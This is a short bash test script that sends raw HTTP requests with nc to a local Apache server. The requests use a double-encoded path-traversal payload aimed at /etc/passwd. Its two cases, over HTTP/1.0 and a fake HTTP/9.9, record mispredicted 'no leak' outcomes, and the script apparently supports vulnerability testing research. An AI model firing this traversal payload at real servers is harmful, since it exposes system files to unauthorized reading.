#!/bin/bash
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# conservative no-leak expectation. Every case here documents a prediction that
# is WRONG: Apache leaks where a reasonable analyst would expect no leak
# (false positive). These intentionally FAIL the assertion.
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | nc localhost "$PORT" > "$log" 2>&1
    check "$name" "$log" no
}

echo "== 1. Surprise leak: HTTP/1.0 request still serves the encoded traversal =="
fp_10() { printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp1_http10_single_leaks fp_10

echo "== 2. Surprise leak: non-existent HTTP version is tolerated as 1.1 =="
fp_99() { printf 'GET %s HTTP/9.9\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp2_http99_tolerated fp_99

finish